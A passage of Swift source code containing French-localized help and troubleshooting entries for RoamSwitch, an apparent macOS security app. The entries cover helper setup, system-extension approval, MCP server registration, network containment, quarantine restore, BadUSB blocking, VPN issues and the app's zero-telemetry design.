                • Sans ClamAV : le filtrage de paquets, la surveillance des ports, l'analyse de liens, la vérification de signature statique et plus continuent de fonctionner.
                """,
                recommendation: "Installez Homebrew et ClamAV si vous souhaitez que les téléchargements et le stockage USB soient analysés automatiquement."
            ),
            LocalizedEntry(
                id: "faq_blueutil_setup",
                title: "Désactivation automatique du Bluetooth (Pro) et configuration de blueutil",
                summary: "La désactivation automatique du Bluetooth en déplacement nécessite l'outil open source `blueutil`.",
                details: """
                • Contexte : macOS ne propose pas d'API publique permettant aux apps de basculer l'alimentation du Bluetooth, donc l'outil en ligne de commande `blueutil` est utilisé.
                • Étapes :
                  1. Exécutez `brew install blueutil` dans Terminal (ou utilisez « 📥 Installer blueutil via Homebrew… » dans le menu).
                  2. Activez « Surveillance des ports et appareils » → « Désactivation auto du Bluetooth sur réseaux non fiables (Pro) ».
                • Si non installé : rien d'autre n'est affecté, et le menu affiche « 🔵 Bluetooth auto-désactivation (non installé) ».
                """,
                recommendation: "Pour éviter le suivi radio et les vulnérabilités Bluetooth sur le Wi-Fi public, exécutez `brew install blueutil` et activez la fonction."
            ),
            LocalizedEntry(
                id: "faq_helper_troubleshooting",
                title: "Que faire lorsque « ⚠️ Assistant non connecté » apparaît",
                summary: "Étapes de récupération lorsque RoamSwitch ne peut pas communiquer avec l'outil assistant privilégié (RoamSwitchHelper).",
                details: """
                1. Choisissez « ⚠️ Approuver l'assistant… » dans le menu et suivez les étapes affichées.
                2. Ouvrez Réglages Système → Général → Éléments de connexion et extensions et assurez-vous que RoamSwitchHelper est activé sous Autoriser en arrière-plan.
                3. Vérifiez que RoamSwitch se trouve dans le dossier Applications (faq_install_location).
                4. Cliquez sur « Réessayer l'enregistrement de l'assistant » dans la fenêtre d'accueil.
                5. Si cela échoue toujours, exécutez `sudo killall RoamSwitchHelper` dans Terminal pour redémarrer l'assistant (launchd le relance automatiquement), puis relancez RoamSwitch.
                """,
                recommendation: "Si l'assistant cesse de répondre juste après une mise à jour de macOS, vérifiez d'abord l'interrupteur des Éléments de connexion, puis essayez `sudo killall RoamSwitchHelper`."
            ),
            LocalizedEntry(
                id: "faq_install_location",
                title: "Emplacement de l'app (lancée en dehors du dossier Applications)",
                summary: "macOS n'enregistre pas l'assistant privilégié pour une app se trouvant en dehors du dossier Applications, donc RoamSwitch doit être placé dans `/Applications` ou `~/Applications` et lancé depuis là.",
                details: """
                • Emplacements ne permettant pas l'enregistrement : Téléchargements ou Bureau, exécution depuis une image disque (.dmg) encore montée, ou lorsque Gatekeeper App Translocation a déplacé l'app vers un emplacement temporaire en lecture seule.
                • Guidage : l'accueil vérifie l'emplacement au lancement et propose « Déplacer vers Applications et relancer » ou « Ouvrir Applications dans le Finder ».
                • Après le déplacement : cliquez sur « Vérifier à nouveau » ou relancez, puis approuvez l'assistant.
                """,
                recommendation: "Faites glisser RoamSwitch depuis l'image disque vers le dossier Applications et lancez-le depuis là."
            ),
            LocalizedEntry(
                id: "faq_system_extension_approval",
                title: "Approuver l'extension système de la Protection des liens",
                summary: "Pour que la Protection des liens fonctionne au mieux (compatible DoH, mode Avertissement), l'extension système de filtrage de contenu doit être approuvée. Jusque-là, elle utilise la solution de repli /etc/hosts.",
                details: """
                • Étapes : « Protection des liens (détection des connexions d'hameçonnage) (Pro) » → « Approuver l'extension système (ouvrir Réglages Système)… » → Réglages Système → Général → Éléments de connexion et extensions, puis autorisez l'extension réseau de RoamSwitch.
                • Après l'approbation : le menu affiche « Application : extension système (compatible DoH) ».
                • Si une erreur d'extension système s'affiche : assurez-vous que l'app se trouve dans le dossier Applications, puis resélectionnez un mode de Protection des liens pour réessayer.
                • Cette méthode ne nécessite ni examen par l'App Store ni demande d'autorisation supplémentaire (signée Developer ID et notarisée).
                • Si vous avez oublié d’approuver : après 10 minutes d’attente, vous recevez une notification et l’élément Protection des liens du menu reçoit 🟡. Vous pouvez ouvrir l’écran à tout moment avec « Approuver l’extension système (ouvrir Réglages Système)… » dans le menu. Tant qu’elle n’est pas approuvée, seule la liste de /etc/hosts agit.
                """,
                recommendation: "Approuvez l'extension système afin que la protection tienne même lorsque votre navigateur utilise le DNS sur HTTPS."
            ),
            LocalizedEntry(
                id: "faq_mcp_setup",
                title: "Configurer le serveur MCP (Claude Desktop, Claude Code et autres)",
                summary: "Comment enregistrer le serveur MCP intégré de RoamSwitch auprès d'un client IA compatible MCP.",
                details: """
                • Chemin du binaire : `/Applications/RoamSwitch.app/Contents/MacOS/RoamSwitchMCPServer`
                • Claude Desktop : ajoutez le chemin du binaire comme `command` sous `mcpServers` dans `~/Library/Application Support/Claude/claude_desktop_config.json`.
                • Claude Code : `claude mcp add roamswitch /Applications/RoamSwitch.app/Contents/MacOS/RoamSwitchMCPServer`
                • Autres clients (Codex CLI et autres) : https://roamswitch.com/mcp-setup.html
                • Langue de réponse : suit le réglage « Langue / Language » de l'app. `get_app_help` accepte un argument `language` par appel.
                • La communication avec le serveur MCP se fait uniquement en stdio local. Les outils MCP qui contactent un hôte externe sont `run_npm_audit_signatures` (registre npm), réservé à Pro et sur option, et `audit_url_safety` une fois ses vérifications réseau activées (requêtes HEAD le long des redirections d'un lien et requêtes DNS pour une adresse e-mail ; désactivées par défaut). `run_active_vuln_scan` sonde 127.0.0.1, et `get_exposed_ports` envoie un HTTP GET vers 127.0.0.1 par port exposé pour lire ses en-têtes. Les outils de diagnostic peuvent envoyer un ping ICMP à la passerelle par défaut du réseau local pour en déterminer l'adresse MAC.
                """,
                recommendation: "Une fois enregistré, demandez à votre IA quelque chose comme « Vérifie l'état de sécurité de mon Mac avec RoamSwitch » et elle vous expliquera les résultats de l'audit."
            ),
        ]
    }

    // MARK: - Troubleshooting: operation

    private static func troubleshootingFrOperation() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "faq_network_cut_off",
                title: "Internet a soudainement cessé de fonctionner (confinement Air-Gap / niveau de protection)",
                summary: "L'Air-Gap d'urgence ou le Verrouillage maximal de RoamSwitch pourraient arrêter le trafic. Comment trouver la cause et lever le confinement.",
                details: """
                • Vérifier : recherchez une fenêtre d'urgence, et vérifiez l'historique des notifications pour des alertes comme DÉFENSE AUTOMATIQUE CRITIQUE, XProtect, usurpation ARP, ou exécution de commande suspecte. Le Wi-Fi peut aussi avoir été désactivé.
                • Lever le confinement : utilisez le bouton de levée dans la fenêtre d'urgence ou la notification. Le réseau et le Wi-Fi reviennent.
                • Rétablissement automatique : pour les déclencheurs de faible confiance (comme ClickFix), le filet de sécurité de l'assistant rétablit le réseau en 10 minutes même sans levée. Pour ceux de forte confiance (leurre de rançongiciel, détection XProtect), le réseau ne se rouvre pas de lui-même : après 1 heure au plus, on passe en mode dégradé jusqu'à ce que vous leviez depuis la fenêtre d'urgence ou la notification. Cela vaut aussi après une fermeture, un plantage ou un redémarrage.
                • Juste après le démarrage : le trafic peut être restreint par la porte de démarrage pendant jusqu'à 90 secondes.
                • Autres causes : le Verrouillage maximal bloque le trafic entrant mais n'empêche pas l'utilisation sortante normale comme la navigation Web. Vérifiez aussi le coupe-circuit VPN (pendant que le tunnel est coupé), le résolveur de la Protection DNS contre les menaces, et les blocages de la Protection des liens.
                """,
                recommendation: "Lorsque le confinement se déclenche, lisez la notification qui l'a déclenché et levez-le une fois que vous avez confirmé que c'est sûr. Si une protection se déclenche souvent à tort, vous pouvez la désactiver individuellement depuis le menu."
            ),
            LocalizedEntry(
                id: "faq_quarantine_false_positive",
                title: "Restaurer un téléchargement mis en quarantaine par erreur",
                summary: "Comment restaurer votre propre script ou binaire de développement mis en quarantaine comme faux positif, et l'exclure des analyses.",
                details: """
                1. Ouvrez Protection contre les malwares → « 📦 Gérer les fichiers en quarantaine… ».
                2. Sélectionnez le fichier parmi les fichiers en quarantaine (le chemin d'origine, le nom de la menace et l'heure de mise en quarantaine sont affichés).
                3. Pour un faux positif certain, cliquez sur « Exclure et restaurer » : il retourne à son emplacement d'origine et ce chemin est exclu des analyses futures. Pour restaurer une seule fois, cliquez sur « Restaurer ».
                4. Pour annuler une exclusion, cliquez sur « Retirer l'exclusion » dans la liste « Chemins exclus des analyses », dans la même fenêtre.
                5. Pour cesser de surveiller un dossier entier, ajustez « ⚙️ Gérer les dossiers surveillés… » sous Protection Web et E-mail.
                """,
                recommendation: "Si vous ne pouvez pas être certain qu'un fichier est sûr, ne le restaurez pas ; choisissez Supprimer définitivement."
            ),
            LocalizedEntry(
                id: "faq_eicar_test",
                title: "J'ai placé un fichier de test EICAR mais je n'ai reçu aucune notification",
                summary: "C'est voulu. La signature de test EICAR est un test inoffensif, donc aucune bannière ne s'affiche et rien n'est mis en quarantaine. La détection est enregistrée dans l'historique des notifications.",
                details: """
                • Comment le confirmer : vérifiez sous Audit de sécurité Mac → « 🔔 Historique des notifications… » la présence de « 🧪 Signature de test EICAR détectée (inoffensive) ».
                • Le fichier : reste où il est.
                • Pour tester le vrai chemin d'alerte : utilisez les simulations en bas de Protection contre les malwares (« Simulation de défense contre les rançongiciels », « Simulation de l'Air-Gap lié à la détection de malware », « Simulation de détection des risques Docker »).
                """,
                recommendation: "Supprimez le fichier EICAR une fois vos tests terminés."
            ),
            LocalizedEntry(
                id: "faq_dev_server_blocked",
                title: "Mon serveur de développement ou mon app de réception LAN n'est pas accessible depuis d'autres appareils",
                summary: "Le blocage automatique des ports d'écoute inconnus bloque peut-être un programme qui vient de commencer à exposer un port. Il reste accessible depuis le Mac lui-même.",
                details: """
                • Vérifier : recherchez dans l'historique des notifications « Port d'écoute inconnu bloqué automatiquement ».
                • Autoriser : utilisez le bouton « Autoriser » de la notification, ou « Ports exposés » → le port → l'écran d'audit des ports. L'autorisation s'applique de façon permanente, par exécutable.
                • Par rapport à l'isolement manuel : un port que vous avez isolé vous-même avec « Isoler le port » est rétabli avec « Désisoler » dans l'écran d'audit des ports.
                • Niveau de protection : sur un réseau en Verrouillage maximal, le pare-feu bloque entièrement les connexions entrantes. Pour autoriser l'accès depuis le réseau local, enregistrez ce réseau et réglez-le sur Protection standard ou Approuvé.
                """,
                recommendation: "Autorisez une fois les apps de réception LAN que vous utilisez régulièrement, comme LocalSend ou Syncthing, et elles ne seront plus jamais bloquées."
            ),
            LocalizedEntry(
                id: "faq_link_guard_false_block",
                title: "La Protection des liens bloque un site légitime / maintient une connexion en attente",
                summary: "Que faire lorsque la Protection des liens bloque un site par erreur ou le maintient en attente en mode Avertissement.",
                details: """
                • Autoriser temporairement : « Autoriser une fois (5 min) » sur la notification de blocage, ou « Autoriser » dans le panneau d'avertissement. Les deux durent 5 minutes.
                • Choix mémorisé : seul « Bloquer » dans le panneau d'avertissement est mémorisé. « Autoriser » dure 5 minutes.
                • Une connexion en attente s'est bloquée d'elle-même : le mode Avertissement bloque s'il n'y a pas de réponse dans environ 8 secondes (échec en mode fermé). Ce résultat n'est pas mis en cache, donc recharger la page redemande.
                • Notification invisible : avec le style de notification bannière, les boutons peuvent être masqués, donc un panneau au premier plan s'affiche aussi. En mode Ne pas déranger, vérifiez l'historique des notifications.
                • Désactiver temporairement : basculez le mode sur « Désactivé ». « Demander d'abord (bloquer sans réponse) » retient toujours les connexions concernées et ne désactive donc pas la fonction.
                """,
                recommendation: "Si un outil professionnel est bloqué à répétition, vérifiez que le domaine ne contient pas de faute de frappe ou de ressemblance suspecte avant de l'autoriser."
            ),
            LocalizedEntry(
                id: "faq_keyboard_blocked",
                title: "Mon clavier externe n'écrit pas (protection BadUSB)",
                summary: "La protection physique du port contre BadUSB bloque la saisie d'un clavier absent de la liste d'autorisation jusqu'à ce que vous l'approuviez.",
                details: """
                • Approuver : cliquez sur « Faire confiance et autoriser » dans la fenêtre « ⚠️ Périphérique USB / clavier inconnu détecté » (utilisez le clavier intégré ou le trackpad).
                • Fenêtre introuvable : débranchez et rebranchez l'appareil pour la faire réapparaître.
                • Stations d'accueil et commutateurs KVM : les appareils dotés d'une fonction clavier intégrée sont aussi couverts. Autorisez-les s'ils sont à vous.
                • Autorisation Accessibilité : le blocage de repli utilisé lorsque l'appareil ne peut pas être saisi de manière exclusive repose sur l'autorisation Accessibilité.
                • Révoquer : retirez-le dans « Paramètres de protection USB / BadUSB… ».
                """,
                recommendation: "N'autorisez pas un appareil qui a déclenché l'avertissement de frappe scriptée ; débranchez-le."
            ),
            LocalizedEntry(
                id: "faq_vpn_troubleshooting",
                title: "Le tunnel VPN ne se connecte pas / aucun trafic ne passe",
                summary: "Que vérifier lorsque le backend WireGuard ou Tailscale ne fonctionne pas.",
                details: """
                • WireGuard : confirmez que `brew install wireguard-tools` est installé et qu'une `.conf` est importée. Si l'état affiche « 🟡 Sans réponse (dernière poignée de main …) », vérifiez le serveur VPN ainsi que les clés et le point de terminaison de la configuration. Le coupe-circuit est activé, donc rien ne passe tant que le tunnel n'est pas établi.
                • Tailscale : confirmez que la CLI est installée et connectée (sinon le menu du VPN affiche la raison et ce qu'il faut faire) et qu'un nœud de sortie est sélectionné. Si « 🟡 Le nœud de sortie sélectionné est hors ligne » s'affiche, choisissez-en un autre.
                • Tailscale depuis l'App Store : le nœud de sortie ne peut pas être défini depuis l'extérieur de l'app, choisissez-le dans l'app Tailscale.
                • Coupe-circuit Tailscale : sur certains réseaux, il peut gêner la connectivité propre de Tailscale ; désactivez-le si vous ne pouvez pas vous connecter.
                • Se déconnecter automatiquement sur les réseaux fiables est un comportement attendu.
                """,
                recommendation: "Commencez par la ligne d'état dans le menu : la poignée de main pour WireGuard, l'état du nœud de sortie pour Tailscale."
            ),
            LocalizedEntry(
                id: "faq_log_audit_repeated_alerts",
                title: "Les notifications de l'audit des journaux n'arrêtent pas d'arriver",
                summary: "Les notifications d'un même type continuent parce que les lignes de ce type continuent. Les anomalies purement statistiques dont le type est indéterminé ne sont pas notifiées.",
                details: """
                • Quand un type continue : la ligne de fréquence passée montre la différence avec l'habitude. La fréquence passée est apprise sur 3 vérifications.
                • Ce qui n'est pas notifié : les nouveaux motifs et pics de fréquence dont le type est indéterminé. Ils figurent dans l'historique des notifications sous « Audit des journaux : nouveaux motifs non classés : N ».
                • Causes fréquentes : mots de passe sudo ou de connexion mal saisis, tentatives de mot de passe SSH depuis l'extérieur, plantages d'apps après une mise à jour.
                • Pour l'arrêter : désactivez « Audit périodique des journaux (Pro) » dans le menu (l'audit manuel reste disponible).
                """,
                recommendation: "Si les échecs de connexion SSH continuent et que vous n'avez pas besoin de la connexion à distance, désactivez-la dans Réglages Système > Général > Partage."
            ),
            LocalizedEntry(
                id: "faq_zero_telemetry",
                title: "Conception de confidentialité Zero Telemetry",
                summary: "RoamSwitch et son serveur MCP n'envoient jamais de résultats d'audit, d'URL, d'informations de port, de journaux ou de contenu de fichier à des serveurs externes. Le seul trafic réseau correspond aux exceptions explicites ci-dessous.",
                details: """
                • Entièrement local : l'audit de sécurité, la surveillance des ports, l'analyse de liens, l'audit des secrets, l'audit des journaux, l'analyse antivirus et la communication MCP restent tous sur l'appareil.
                • Exceptions :
                  - L'activation et la désactivation de licence (uniquement lorsque vous agissez) et l'ouverture de la page d'achat
                  - Les vérifications de mise à jour de l'app (Sparkle)
                  - Les mises à jour des définitions ClamAV (`freshclam`)
                  - La vérification manuelle d'un lien (uniquement lorsque vous la lancez : une requête HEAD vers l'URL saisie et les cibles de ses redirections ; pour une adresse e-mail, aussi des requêtes DNS sur les enregistrements MX, SPF et DMARC du domaine ; rien n'est envoyé à une API d'analyse ni au développeur)
                  - L'outil MCP `audit_url_safety`, seulement si vous activez ses vérifications réseau dans la fenêtre de vérification de lien (désactivé par défaut) : les mêmes requêtes HEAD et requêtes DNS que la vérification manuelle, pour les liens transmis par une IA, jamais vers une adresse interne
                  - Une requête HEAD vers un raccourcisseur quand un lien court (22 noms) est ouvert avec « Vérifier un lien avant de l’ouvrir » (Pro, désactivé par défaut) : elle lit seulement la destination, ne se connecte jamais à cette page, n’enregistre ni l’URL ni la destination et n’envoie rien au développeur
                  - Les téléchargements de la liste de menaces de la Protection des liens, des cartes de CVE des paquets, et des cartes de CVE de vulnérabilités (la liste chaque jour, les cartes environ une fois par semaine ; en réception seule, vérifiées par signature, sans envoi d'identifiants ; la mise à jour automatique de la Protection des liens peut être désactivée)
                  - Le trafic normal vers les fournisseurs VPN et DNS sécurisé que vous configurez
                  - Les sondes non destructives de la vérification active des vulnérabilités vers 127.0.0.1 (ce Mac lui-même)
                  - La vérification des signatures npm (opt-in, Pro uniquement) contacte registry.npmjs.org lorsqu'elle est lancée
                • Il n'existe nulle part dans le code de télémétrie ni de collecte d'utilisation. Même le rappel d'approbation de l'assistant fonctionne uniquement à partir d'un compteur sur l'appareil.
                • Contrôle des données téléchargées : le flux de menaces, les cartes CVE et les règles web ne sont utilisés qu'après vérification de leur manifeste signé. Un manifeste daté de plus de 60 jours ou de plus d'un jour dans le futur, et une version plus ancienne que celle installée, ne sont pas utilisés. La clé de signature peut être changée et révoquée par le manifeste, et une signature faite avec une clé révoquée ou expirée n'est pas acceptée. L'assistant privilégié revérifie la liste des liens avec son propre état. Ces contrôles n'envoient rien.
                """,
                recommendation: "Il est sûr à utiliser dans des environnements professionnels hautement confidentiels et des configurations de développement personnelles sans craindre de fuite de données."
            ),
            LocalizedEntry(
                id: "feat_diagnostic_statuses",
                title: "États des éléments du diagnostic (réussi, échoué, indéterminé, sans objet) et signification du score",
                summary: "Chaque élément du diagnostic de sécurité est réussi, échoué (à corriger), indéterminé ou sans objet. Les éléments indéterminés et sans objet ne comptent ni comme réussis ni comme échoués et n'entrent pas dans le score. Le score est la part des éléments réussis parmi ceux qui ont pu être jugés.",
                details: """
                • Réussi signifie que la norme est respectée ; échoué signifie qu'elle ne l'est pas, avec un conseil d'amélioration.
                • Indéterminé signifie qu'aucun jugement fiable n'a pu être rendu sur ce Mac ; ce n'est pas un échec. La raison est donnée sous forme de code indépendant de la langue (`inconclusiveReason` dans get_security_report, `reason` dans verify_security_findings). helper_unavailable : l'assistant privilégié n'est pas connecté, donc un élément qui exige root, comme l'audit de sudoers, ne peut pas être lu. location_unavailable : la lecture du Wi-Fi exige l'autorisation de localisation. gateway_unknown et no_baseline : la vérification ARP n'a pas de passerelle par défaut, ou pas de référence de confiance à comparer. tool_failed : une commande utilisée pour la vérification a échoué (la liste des ports ouverts, par exemple). not_verifiable : le réglage n'est pas de forme standard et ne peut être déclaré ni activé ni désactivé (une configuration SIP personnalisée, par exemple). not_measured : pas encore mesuré.
                • Sans objet signifie que l'élément ne s'applique pas dans cette situation (une protection désactivée volontairement sur un réseau de confiance, par exemple).
                • Score = éléments réussis ÷ éléments jugés (réussis + échoués), plus les protections que le préréglage des réglages active. Les éléments non lus n'apparaissent pas dans le score : réduisez d'abord les éléments indéterminés avant de lire le score.
                """,
                recommendation: "Supprimez la cause que nomme le code de raison : connectez l'assistant privilégié, accordez à RoamSwitch l'autorisation de localisation pour la lecture du Wi-Fi, puis actualisez le diagnostic. Avec MCP, passez checkIds à verify_security_findings pour réévaluer seulement ces éléments."
            ),
            LocalizedEntry(
                id: "feat_open_url_check",
                title: "Vérification avant l'ouverture d'un lien (change le navigateur web par défaut) (Pro)",
                summary: "Un lien cliqué dans n'importe quelle application (messagerie, PDF, messagerie instantanée) est vérifié avec l'URL entière, chemin et requête compris, avant l'ouverture par le navigateur. Seul un lien suspect affiche d'abord une fenêtre ; les autres vont directement au navigateur qui était par défaut. Désactivé par défaut.",
                details: """
                • L'activer fait de RoamSwitch le navigateur web par défaut (macOS demande confirmation). Le navigateur précédent est mémorisé et rétabli à la désactivation.
                • L'analyse est celle du vérificateur de liens manuel (la liste de menaces de ce Mac, un sosie d'une marque connue, un sous-domaine trompeur, un domaine de premier niveau risqué). Avec les mêmes verdicts que la protection des liens (autoriser, avertir, bloquer), seul un lien à avertir ou à bloquer affiche une fenêtre. La réponse par défaut est « Ne pas ouvrir ».
                • Sans Pro (licence expirée, par exemple), rien n'est demandé et chaque lien est transmis au navigateur précédent.
                • Un lien dans lequel l’analyse ne trouve rien est aussi comparé à la liste de chemins de ce Mac (URL complètes de pages d’hameçonnage). La comparaison lit seulement un fichier local.
                • Pour un lien court (22 noms), une requête HEAD au raccourcisseur lit la destination, et c’est cette page qui est évaluée. Si elle est signalée, le premier motif de la fenêtre nomme son hôte. Si la destination est inconnue (hors ligne, raccourcisseur sans redirection), le lien court lui-même est évalué comme avant.
                • Le texte d’un courriel n’est pas lu, et un lien qu’une app ouvre dans son navigateur intégré n’est pas visible. La seule connexion est cette requête HEAD vers un raccourcisseur pour un lien court : aucune connexion à la page de destination, ni l’URL ni la destination ne sont enregistrées, rien n’est envoyé au développeur. Les autres liens ne provoquent aucune connexion.
                """,
                recommendation: "Activez ou désactivez-le avec « Vérifier un lien avant de l'ouvrir (Pro)… » dans le menu Protection contre les malwares. Vous pouvez aussi choisir vous-même le navigateur web par défaut dans Réglages Système > Bureau et Dock. Un préréglage ne change pas ce réglage de lui-même."
            ),
        ]
    }
}
